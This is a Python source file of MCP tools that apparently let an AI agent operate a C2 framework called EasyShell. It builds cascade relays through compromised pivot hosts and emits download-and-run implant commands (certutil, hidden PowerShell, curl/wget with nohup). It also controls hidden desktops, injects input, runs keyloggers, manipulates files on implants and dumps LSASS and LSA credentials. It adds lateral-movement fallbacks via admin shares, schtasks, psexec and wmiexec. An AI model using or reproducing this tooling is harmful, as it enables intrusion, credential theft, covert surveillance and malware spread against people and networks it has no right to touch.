async def easyshell_cascade_options(parent_uid: str) -> str:
    """级联投递的可选项（下拉数据源）：中继网卡 / 子机可达的上级 IP / 候选端口 / 可用监听器。

    先调这个再调 cascade_deliver，别凭记忆手填网卡 —— 现场最常见的错就是把「入口网卡」
    当成子机可达网卡填进去（子机根本连不到），结果建了桥也投递不动。

    Args:
        parent_uid: 上级主机（已控跳板机）UID，可传前缀
    """
    api = _get_api()
    try:
        p_uid = await _resolve_uid(api, parent_uid.strip())
    except ValueError as e:
        return str(e)
    if not p_uid:
        return "parent_uid 不能为空（先 easyshell_list_clients 拿跳板机 uid）"
    resp = await api.get("client/cascade/options", params={"uid": p_uid})
    if not _ok(resp):
        return f"查询失败: {_err(resp)}"
    d = resp.get("data") or {}
    if not isinstance(d, dict):
        return f"查询失败: 返回结构异常 {str(d)[:200]}"

    segs = d.get("relaySegments") or []
    hosts = d.get("deliverHosts") or []
    bports = d.get("bridgePorts") or []
    dports = d.get("deliverPorts") or []
    listeners = d.get("listeners") or []

    lines = [f"级联投递可选项（上级 {p_uid[:12]}…）", "-" * 46]
    lines.append("中继网卡（relay_ip）：")
    if segs:
        for s in segs:
            if isinstance(s, dict):
                lines.append(f"  - {s.get('ip')}（{s.get('source')}）")
    else:
        lines.append("  （无：该主机没上报内网/外网 IP，需手动指定）")
    lines.append("子机可达的上级 IP（deliver_host，留空=桥所在网卡）：")
    if hosts:
        for s in hosts:
            if isinstance(s, dict):
                lines.append(f"  - {s.get('ip')}（{s.get('source')}）")
    else:
        lines.append("  （无）")

    def _ports(rows: list) -> str:
        out = []
        for r in rows:
            if not isinstance(r, dict):
                continue
            mark = "已占用" if r.get("used") else "可用"
            out.append(f"{r.get('port')}({mark})")
        return "、".join(out) or "—"

    lines.append(f"桥端口（bridge_port）：{_ports(bports)}")
    lines.append(f"投递中继端口（deliver_port）：{_ports(dports)}")
    if d.get("defaultBridge") or d.get("defaultDeliver"):
        lines.append(
            f"建议默认：bridge_port={d.get('defaultBridge') or '10800'}，"
            f"deliver_port={d.get('defaultDeliver') or '18080'}"
        )
    lines.append("可用 C2 监听器（listenAddress）：")
    if listeners:
        for it in listeners:
            if isinstance(it, dict):
                lines.append(f"  - {it.get('type')} {it.get('listenAddress')}（connect={it.get('connect')}）")
    else:
        lines.append("  （无运行中的 websocket/tcp 监听器：先 easyshell_add_listener）")
    lines.append("")
    lines.append("下一步：easyshell_cascade_deliver(parent_uid=…, relay_ip=<上面网卡>, os_name=…)")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_cascade_deliver(
    parent_uid: str,
    c2_listener: str = "",
    os_name: str = "windows",
    arch: str = "amd64",
    child_host: str = "",
    relay_ip: str = "",
    bridge_port: int = 10800,
    deliver_port: int = 18080,
    deliver_host: str = "",
    duration_seconds: int = 900,
    wait_seconds: int = 0,
    force_new_bridge: bool = False,
) -> str:
    """**级联投递（内网横向首选）**：一次调用完成「建桥 → 开窗 → 中继 → 投递命令」。

    返回的命令可以直接在子机的任何命令通道里执行（webshell 命令执行、RCE 回显、
    cmd /c start …），它会让子机从**父机**拉取带 outboundProxy 的植入体并启动：

        子机 ─H TTP→ 父机:<deliver_port> ─反向隧道→ TeamServer:<C2端口>/file/<arch>?proxy=<桥>

    与 easyshell_oneclick_command 的区别：
      · 一键命令把 URL 指向监听器 ConnectAddress（TeamServer），内网子机拉不到；
      · 本工具把 URL 指向**父机**，并把桥地址作为 ?proxy= 让服务端现场生成载荷 ——
        子机跑起来直接连父机桥，桥再把它桥回 C2（自动落 parent/child）。

    Args:
        parent_uid: 跳板机（已控入口机）UID（可用前缀）
        c2_listener: C2 监听器 ListenAddress（如 0.0.0.0:8080）；留空自动挑 websocket/tcp
        os_name: 子机系统 windows | linux | darwin
        arch: amd64 | 386 | arm64 | arm | loong64
        child_host: 子机 IP（用于挑「与子机同 /24」的中继网卡；可留空）
        relay_ip: 父机在子机网段的网卡 IP（必填，例 192.168.32.52；不能留空或 0.0.0.0）
        bridge_port: 桥端口（父机侧监听），默认 10800；被占会自动顺延
        deliver_port: 投递中继端口（父机侧监听，子机要能访问），默认 18080
        deliver_host: 子机访问父机用的 IP（留空=桥所在网卡 IP）
        duration_seconds: 分阶段端点窗口时长，默认 900，上限 3600
        wait_seconds: 投递后等子机上线的秒数（默认 0：命令要先返回给调用方执行，默认等待没有意义）
        force_new_bridge: True 强制新建桥（默认复用同端口的桥）
    """
    api = _get_api()
    out: list[str] = []
    try:
        p_uid = await _op_uid(api, parent_uid.strip())
    except ValueError as e:
        return f"父机 UID 解析失败: {e}"
    if not p_uid:
        return "parent_uid 不能为空（先 easyshell_list_clients 拿跳板机 uid）"

    clients = await _fetch_clients(api)
    parent = next((c for c in clients if str(c.get("Uid", "")).strip() == p_uid), None)
    if parent is None:
        return f"客户端列表里没有 {p_uid[:12]}…；先 easyshell_list_clients 确认跳板机在线"
    if not _online_flag(parent.get("Online", "")):
        return f"父机 {p_uid[:12]}… 当前离线：级联桥建不起来（离线会话不能当跳板）"

    relay_ip = str(relay_ip or "").strip()
    if not relay_ip:
        return (
            "必须指定 relay_ip：父机在子机所在网段的网卡 IP（例 192.168.32.52）。"
            "先 easyshell_cascade_options(parent_uid=…) 看候选，不能留空或使用 0.0.0.0。"
        )
    try:
        _rip = ipaddress.ip_address(relay_ip)
    except ValueError:
        return f"relay_ip 不是合法 IP：{relay_ip}"
    if _rip.version != 4 or _rip.is_unspecified:
        return f"relay_ip 必须是具体 IPv4（不能是 0.0.0.0/::）：{relay_ip}"

    known_uids = {str(c.get("Uid", "")).strip() for c in clients}

    # 优先走服务端编排（与 Web「精简级联上线」同一段逻辑）：建桥/开窗/中继/自检都在一处。
    # 老服务端没有这个路由时返回空串，回退到下面这套本地编排。
    api_text = await _cascade_deliver_via_api(
        api, p_uid,
        c2_listener=c2_listener,
        os_name=os_name,
        arch=arch,
        child_host=child_host,
        relay_ip=relay_ip,
        bridge_port=bridge_port,
        deliver_port=deliver_port,
        deliver_host=deliver_host,
        duration_seconds=duration_seconds,
        force_new_bridge=force_new_bridge,
    )
    if api_text:
        if wait_seconds and wait_seconds > 0:
            hit = await _wait_cascade_child(api, p_uid, known_uids, wait_seconds)
            api_text += "\n\n" + (
                hit or f"等 {wait_seconds}s 未见新会话：先确认子机能访问父机投递端口，再检查命令回显。"
            )
        return api_text

    # ① C2 监听器（必须有分阶段端点）
    listeners = await _fetch_listeners(api)
    chosen, note = _pick_cascade_listener(listeners, c2_listener)
    if chosen is None:
        return f"找不到可用的 C2 监听器：{note}"
    l_type = str(chosen.get("Type", "")).strip().lower()
    l_listen = str(chosen.get("ListenAddress", "")).strip()
    c2_port = _listener_port_of(chosen)
    if not c2_port:
        return f"监听器 {l_listen} 解析不出端口，无法做中继"
    if chosen.get("Status") != 1:
        return f"监听器 {l_listen} 处于停止状态：先 easyshell_listener_control('open', '{l_listen}')"
    out.append(f"C2 监听器: {l_type} {l_listen}（connect={chosen.get('ConnectAddress','?')}）" + (f" | {note}" if note else ""))

    # ② 中继网卡
    auto_relay, relay_note = _pick_relay_ip(parent, child_host)
    relay = relay_ip
    if not relay:
        return f"父机没有可用中继 IP：{relay_note}"
    out.append(relay_note if not relay_ip.strip() else f"中继网卡 {relay}（调用方指定）")

    # ③ 级联桥（父机侧 LISTEN，逐帧加密，桥接回 C2 端口）
    bridge_addr = ""
    bridge_note = ""
    ports = [int(bridge_port or 10800)]
    if not force_new_bridge:
        ports += [10800, 11800, 12800, 13800, 18081]
    seen: set[int] = set()
    for bp in ports:
        if bp in seen or bp <= 0 or bp > 65535:
            continue
        seen.add(bp)
        resp = await api.post("client/relay-address", json_body={
            "uid": p_uid,
            "listener": l_type,
            "port": str(bp),
            "preview": False,
            "forceNew": bool(force_new_bridge),
            **({"ip": relay} if relay else {}),
        })
        if _ok(resp):
            d = resp.get("data") or {}
            bridge_addr = str(d.get("address") or "")
            if bridge_addr:
                bridge_note = f"级联桥{'复用' if d.get('reuse') else '新建'}: {bridge_addr}"
                break
        else:
            bridge_note = f"端口 {bp}: {_err(resp)}"
    if not bridge_addr:
        return "\n".join(out + [
            f"级联桥建不起来：{bridge_note}",
            "处置：换 bridge_port；多网卡时用 relay_ip 指定与子机同段的网卡；"
            "父机若是轮巡休眠会话先 easyshell_set_sleep 调小或等它回连。",
        ])
    out.append(bridge_note)

    # ④ 分阶段端点窗口（子机拉载荷用）
    out.append(await _stage_window(api, l_listen, duration_seconds))

    # ⑤ 本机自检：确认「带 proxy 的载荷」真的能拉到（挡掉类型不支持/路径错/窗口没开）
    stage_path = str((await _settings_map(api)).get("one_click_stage_path") or "").strip() or _ONE_CLICK_DEFAULT_PATH
    if not stage_path.startswith("/"):
        stage_path = "/" + stage_path
    try:
        arch_seg = _stage_arch_segment(os_name, arch)
    except ValueError as e:
        return "\n".join(out + [f"架构不支持：{e}"])
    ok, test_msg = await _stage_selftest(api, c2_port, stage_path, arch_seg, bridge_addr)
    out.append(("自检: " if ok else "自检未通过: ") + test_msg)

    # ⑥ 反向中继：父机 <relay_ip>:<deliver_port> → TeamServer <c2_host>:<c2_port>
    c2_local_host = _listener_local_host(chosen, api)
    relay_ok = False
    relay_msg = ""
    used_port = int(deliver_port or 18080)
    for dp in [used_port] + [p for p in _CASCADE_DELIVER_PORTS if p != used_port]:
        ok_relay, msg, _ = await _ensure_backward_relay(
            api, p_uid, relay, dp, c2_port, c2_local_host, f"级联投递中继 → C2:{c2_port}"
        )
        if ok_relay:
            relay_ok, relay_msg, used_port = True, msg, dp
            break
        relay_msg = msg
    out.append(relay_msg)
    if not relay_ok:
        out.append("结论：中继没建起来，子机拉不到载荷。检查父机端口是否被占（换 deliver_port）。")
        return "\n".join(out)

    # ⑦ 投递地址与命令
    host_for_child = deliver_host.strip() or bridge_addr.split("://")[-1].rsplit(":", 1)[0] or relay
    stage_url = (
        f"http://{host_for_child}:{used_port}{stage_path}/{arch_seg}?proxy={bridge_addr}"
    )
    osn = str(os_name or "windows").strip().lower()
    if osn in ("win", "win32"):
        osn = "windows"
    remote_name = f"%TEMP%\\es_{used_port}.exe"
    if osn == "windows":
        run_cmd = (
            f'certutil -urlcache -split -f "{stage_url}" "{remote_name}" '
            f'& start "" "{remote_name}"'
        )
        run_cmd_ps = (
            f'powershell -NoP -W Hidden -C "IWR -UseBasicParsing -Uri \'{stage_url}\' '
            f'-OutFile $env:TEMP\\es_{used_port}.exe; Start-Process $env:TEMP\\es_{used_port}.exe"'
        )
    else:
        remote_name = f"/tmp/.es_{used_port}"
        run_cmd = (
            f"curl -fsSL -m180 '{stage_url}' -o {remote_name} && chmod +x {remote_name} "
            f"&& nohup {remote_name} >/dev/null 2>&1 &"
        )
        run_cmd_ps = f"wget -q -T180 -O {remote_name} '{stage_url}' && chmod +x {remote_name} && {remote_name} &"

    out += [
        "",
        f"投递 URL（子机视角，父机 {host_for_child}:{used_port}）:",
        f"  {stage_url}",
        "",
        f"[{osn}] 在子机的命令通道里执行（webshell / RCE / cmd exec 均可）:",
        f"  {run_cmd}",
        "备用（没有 certutil / curl 时）:",
        f"  {run_cmd_ps}",
        "",
        "执行后：子机会先连父机 " + bridge_addr + "（桥），桥回连 C2；"
        "随后 easyshell_list_clients 应出现 ParentUid=父机 的新会话。",
    ]

    # ⑧ 等上线（可选）
    if wait_seconds and wait_seconds > 0:
        hit = await _wait_cascade_child(api, p_uid, known_uids, wait_seconds)
        out.append(hit or f"等 {wait_seconds}s 未见新会话：先确认子机能访问 {host_for_child}:{used_port}"
                          f"（父机防火墙/网段），再检查命令是否有回显。")

    out += [
        "",
        "投递不通时的备选（按顺序试，别同时上）:",
        "  1) 管理共享：easyshell_upload_file 传到父机 → 父机 exec `copy /y 本机文件 \\\\子机\\C$\\Windows\\Temp\\x.exe`"
        " → schtasks/wmic 起进程（需要管理员凭据）",
        "  2) 隧道作业：easyshell_start_socks5(父机) → 本机工具经代理直连子机（psexec/wmiexec/ssh/scp）",
        "  3) 兜底 Web 投递：easyshell_start_webdelivery(…, outbound_proxy=桥地址) + 反向隧道把投递端口中继到父机",
        "",
        "回收：隧道留在表里便于复投（easyshell_list_tunnels 看）；窗口过期后重新调用本工具即可换新命令。",
    ]
    return "\n".join(out)


# ============================================================
# 级联（cascade）专项工具：单步原语 + 端到端自检
#
#   easyshell_cascade_plan     —— 只读预检：这条路走不走得通、下一步该调哪个工具
#   easyshell_cascade_deliver  —— 级联投递一条龙（首选；见上面的长注释）
#   easyshell_cascade_bridge   —— 只建桥（父机 LISTEN → C2 端口），一般由 deliver 内部调用
#   easyshell_cascade_verify   —— 建隧道→探测→清理，验收级联链路是否真的通
#
# 多级级联做法（每级走同一段逻辑）：
#   第1级: cascade_deliver(parent_uid=入口机) → 拿到投递命令 → 子机上执行 → 上线（parent=入口机）
#   第2级: cascade_deliver(parent_uid=第1级子机) → 再下一层 …… 逐级重复，N 级同理。
#   需要「先把客户端文件生成本地」时用 gen_payload(outbound_proxy=桥地址)；
#   需要手工指定网卡时用 set_relay_ip 或 relay_ip 参数。
# ============================================================


@mcp.tool()
async def easyshell_cascade_bridge(
    uid: str,
    port: int = 10800,
    listener: str = "tcp",
    ip: str = "",
    force_new: bool = False,
) -> str:
    """在指定主机上创建/复用「级联上线桥」，返回子机应使用的出口地址。

    多级级联：对第 1 级建桥 → 用返回的 address 作为第 2 级子机的 outboundProxy
    → 第 2 级上线后再对它建桥 → 第 3 级子机用第 2 级返回的 address，逐级重复。

    Args:
        uid: 作为「父机」的主机 UID（级联链上一跳）
        port: 桥上监听端口（默认 10800）
        listener: 子机将使用的协议/监听地址（默认 tcp；也可传 tcp://1.2.3.4:8080 指定地址）
        ip: 多网卡时手动指定中继网段 IP（空=自动：手动级联IP>内网IP>外网IP）
        force_new: True 强制新建桥（不复用已有桥）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    body = {
        "uid": uid,
        "listener": (listener or "tcp").strip(),
        "port": str(port or 10800),
        "preview": False,
        "forceNew": bool(force_new),
    }
    if ip.strip():
        body["ip"] = ip.strip()
    resp = await api.post("client/relay-address", json_body=body)
    if not _ok(resp):
        return f"级联桥创建失败: {_err(resp)}"
    data = resp.get("data") or {}
    address = str(data.get("address") or "")
    if not address:
        return f"级联桥创建失败（无地址返回）: {str(data)[:200]}"
    lines = [
        f"级联桥{'复用' if data.get('reuse') else '新建'}: {address}",
        f"父机 uid: {uid[:12]}",
        f"桥监听: {data.get('listenerType')}://{data.get('ip')}:{data.get('listenerPort')}",
    ]
    segs = data.get("segments") or []
    if isinstance(segs, list) and segs:
        lines.append("可选出口段: " + ", ".join(
            f"{s.get('ip')}({s.get('source')})" for s in segs if isinstance(s, dict)))
    lines.append(
        "下一步：生成子机时 listener 填 TeamServer 的 C2 地址、outboundProxy 填上面的 address；"
        "子机上线后若要再接一级，对它再调本工具。")
    return "\n".join(lines)


@mcp.tool()
async def easyshell_cascade_verify(
    uid: str,
    target: str = "127.0.0.1:80",
    port: int = 0,
    keep: bool = False,
) -> str:
    """级联链路端到端自检：建 SOCKS5 隧道 → 经隧道探测目标 → 默认自动清理。

    Args:
        uid: 待验证的出口主机 UID（级联场景填子机 UID）
        target: 探测目标 host:port（默认 127.0.0.1:80）
        port: 隧道端口，0=自动选空闲端口
        keep: True 保留隧道（便于随后手工 curl / 挂代理池）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    if port <= 0:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
        s.close()
    resp = await api.post("socks5/start", json_body={
        "uid": uid, "Socks5port": str(port), "Type": "socks5",
        **_tunnel_remark("cascade-verify"),
    })
    if not _ok(resp):
        return f"建隧道失败: {_err(resp)}"

    route_hint = _format_route_hint(await _fetch_tunnel_route(api, uid))
    probe = await easyshell_tunnel_probe(uid=uid, port=port, target=target)
    passed = ("不通" not in probe) and ("失败" not in probe)

    if not keep:
        await api.post("socks5/close", json_body={"uid": uid, "Socks5port": str(port)})
        await api.post("socks5/delete", json_body={"uid": uid, "Socks5port": str(port)})

    tail = ("（隧道已清理）" if not keep
            else f"（隧道保留: curl --socks5 127.0.0.1:{port} http://{target}）")
    return "\n".join([
        f"级联链路验证: {'通过' if passed else '失败'}  出口={uid[:12]}  目标={target}",
        probe.strip(),
        route_hint,
        tail,
    ])


@mcp.tool()
async def easyshell_hvnc(uid: str, action: str = "status", app: str = "") -> str:
    """HVNC 隐藏桌面：在不打扰用户当前会话的前提下操作其桌面。

    Args:
        uid: 植入体 UID
        action: status=查看状态 | launch=启动隐藏桌面 | start_app=在其中启动程序 | stop=停止
        app: action=start_app 时要启动的程序，如 explorer.exe / cmd.exe
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    act = (action or "status").strip().lower()
    if act == "status":
        resp = await api.get("client/hvnc/config", params={"uid": uid})
    elif act == "launch":
        resp = await api.post("client/hvnc/launch", json_body={"uid": uid})
    elif act == "start_app":
        if not app.strip():
            return "action=start_app 需要 app（如 explorer.exe）"
        resp = await api.post("client/hvnc/start-app", json_body={"uid": uid, "app": app.strip()})
    elif act == "stop":
        resp = await api.post("client/hvnc/stop", json_body={"uid": uid})
    else:
        return f"未知 action: {action}（status/launch/start_app/stop）"
    if not _ok(resp):
        return f"HVNC {act} 失败: {_err(resp)}"
    return f"HVNC {act} ok: {json.dumps(resp.get('data'), ensure_ascii=False)[:600]}"


@mcp.tool()
async def easyshell_screen_input(
    uid: str,
    action: str,
    x: int = 0,
    y: int = 0,
    text: str = "",
    key: str = "",
    wheel_delta: int = 0,
) -> str:
    """向植入体桌面注入鼠标/键盘事件（配合 easyshell_screen_capture 使用）。

    Args:
        uid: 植入体 UID
        action: move | click | doubleclick | rightclick | wheel | key | text
        x / y: 屏幕坐标（move/click 等）
        text: action=text 时输入的文本
        key: action=key 时的按键名（如 enter / tab / esc / f5）
        wheel_delta: action=wheel 时的滚动量（正负表示方向）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    body = {"uid": uid, "action": action.strip(), "x": int(x), "y": int(y)}
    if text:
        body["text"] = text
    if key:
        body["key"] = key
    if wheel_delta:
        body["wheelDelta"] = int(wheel_delta)
    resp = await api.post("client/screen/input", json_body=body)
    if not _ok(resp):
        return f"输入注入失败: {_err(resp)}"
    return f"已注入 {action}（x={x} y={y}）"


@mcp.tool()
async def easyshell_screen_keylog(
    uid: str,
    action: str = "status",
    flush_sec: int = 0,
    tail: int = 200,
) -> str:
    """键盘记录：查看/启停植入体上的按键采集。

    Args:
        uid: 植入体 UID
        action: status=读取当前记录 | start=开始采集 | stop=停止采集 | flush=立即落盘
        flush_sec: action=start 时每隔多少秒落盘一次（0=服务端默认）
        tail: 返回末尾多少条记录
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    body = {"uid": uid, "action": (action or "status").strip().lower(), "tail": int(tail)}
    if flush_sec:
        body["flushSec"] = int(flush_sec)
    resp = await api.post("client/screen/keylog", json_body=body)
    if not _ok(resp):
        return f"键盘记录操作失败: {_err(resp)}"
    return f"keylog {body['action']} ok: {json.dumps(resp.get('data'), ensure_ascii=False)[:1200]}"


@mcp.tool()
async def easyshell_file_op(
    uid: str,
    action: str,
    path: str,
    target: str = "",
    refresh_path: str = "",
) -> str:
    """文件批量操作（走 v2 /client/file/batch，一条请求一个 op）。

    旧的 /client/file/{copy,mkdir,rename} 已下线（410 file_api_gone），必须走本接口。

    Args:
        uid: 植入体 UID
        action: mkdir=建目录 | rename=改名/移动 | copy=复制 | delete=删除 | touch=改时间戳
        path: 源路径（相对目标系统的完整路径，Windows 用正斜杠）
        target: action=rename/copy 时的目标路径
        refresh_path: 操作后顺带刷新的目录（省一次 /file/list）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    act = (action or "").strip().lower()
    if act not in ("mkdir", "rename", "move", "copy", "delete", "rm", "touch", "stamp"):
        return f"不支持的 action: {action}（mkdir/rename/copy/delete/touch）"
    op = {"op": act, "path": path}
    if act in ("rename", "move", "copy") and target.strip():
        op["target"] = target.strip()
    body = {"uid": uid, "ops": [op]}
    if refresh_path.strip():
        body["refreshPath"] = refresh_path.strip()
    resp = await api.post("client/file/batch", json_body=body, timeout=120)
    if not _ok(resp):
        return f"文件操作失败({act}): {_err(resp)}"
    return f"文件操作 {act} 已下发: {path}" + (f" -> {target}" if op.get("target") else "")


@mcp.tool()
async def easyshell_download_control(uid: str, action: str, file_path: str = "") -> str:
    """控制下载任务：暂停 / 恢复 / 取消 / 删除记录。

    Args:
        uid: 植入体 UID
        action: pause | resume | cancel | delete
        file_path: 目标文件在植入体上的路径（delete 时可留空表示已完成的都清）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    act = (action or "").strip().lower()
    if act not in ("pause", "resume", "cancel", "delete"):
        return f"不支持的 action: {action}（pause/resume/cancel/delete）"
    body = {"uid": uid}
    if file_path.strip():
        body["filePath"] = file_path.strip()
    resp = await api.post(f"client/downloads/{act}", json_body=body)
    if not _ok(resp):
        return f"下载控制失败({act}): {_err(resp)}"
    return f"下载任务已 {act}: {file_path or '(全部匹配项)'}"


@mcp.tool()
async def easyshell_set_relay_ip(uid: str, relay_ip: str) -> str:
    """手动指定级联中继 IP（多网卡/多网段时用于决定子机回连走哪个地址）。

    Args:
        uid: 作为父机的主机 UID
        relay_ip: 子机应连接的中继网段 IP；空字符串表示恢复自动推断
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    resp = await api.post("client/topology/relayip",
                          json_body={"uid": uid, "RelayIP": (relay_ip or "").strip()})
    if not _ok(resp):
        return f"设置中继 IP 失败: {_err(resp)}"
    return f"中继 IP 已设为 {relay_ip or '(自动推断)'}；后续 cascade_bridge 会用它"


@mcp.tool()
async def easyshell_extract_credentials(
    uid: str,
    action: str = "capabilities",
    mode: str = "session",
    system_path: str = "",
    security_path: str = "",
    keep_local: bool = False,
    hive_dir: str = "",
) -> str:
    """凭据主动提取：能力探测 / LSASS 提取 / LSA secrets / 离线解析 / 结果列表与下载。

    Args:
        uid: 植入体 UID
        action: capabilities=探测解析器与通道 | lsass=对目标提取 LSASS |
            lsa_secrets=提取 LSA secrets | offline=解析服务端已有 hive |
            records=查看提取记录 | dumps=列出 dump 文件 | dump_download=下载 dump
        mode: action=lsass/lsa_secrets 时 session（对目标下发）| offline（解析已有 hive）
        system_path / security_path: action=offline 时的 hive 路径（留空自动在 Downloads/<uid> 找）
        keep_local: 是否保留服务端 hive 副本（默认清理）
        hive_dir: 会话导出时目标侧落盘目录（默认 %TEMP%<rand>）
    """
    api = _get_api()
    uid = await _op_uid(api, uid.strip())
    act = (action or "capabilities").strip().lower()

    if act == "capabilities":
        resp = await api.get("credential/capabilities", params={"uid": uid})
    elif act == "records":
        resp = await api.get("credential/extract/records", params={"uid": uid})
    elif act == "dumps":
        resp = await api.get("credentials/dumps", params={"uid": uid})
    elif act == "dump_download":
        resp = await api.post("credentials/dumps/download",
                              json_body={"uid": uid, "systemPath": system_path,
                                         "securityPath": security_path})
    elif act in ("lsass", "lsa_secrets", "offline"):
        path = {"lsass": "credential/lsass/extract", "lsa_secrets": "credential/lsa-secrets",
                "offline": "credential/lsa-secrets"}[act]
        body = {"uid": uid, "mode": ("offline" if act == "offline" else (mode or "session")),
                "keepLocal": bool(keep_local)}
        if system_path.strip():
            body["systemPath"] = system_path.strip()
        if security_path.strip():
            body["securityPath"] = security_path.strip()
        if hive_dir.strip():
            body["hiveDir"] = hive_dir.strip()
        resp = await api.post(path, json_body=body, timeout=300)
    else:
        return f"未知 action: {action}"

    if not _ok(resp):
        return f"凭据提取失败({act}): {_err(resp)}"
    return f"凭据 {act} ok: {json.dumps(resp.get('data'), ensure_ascii=False)[:1500]}"


register_webshell_tools(mcp, api_factory=_get_ws_api)


if __name__ == "__main__":
    mcp.run()
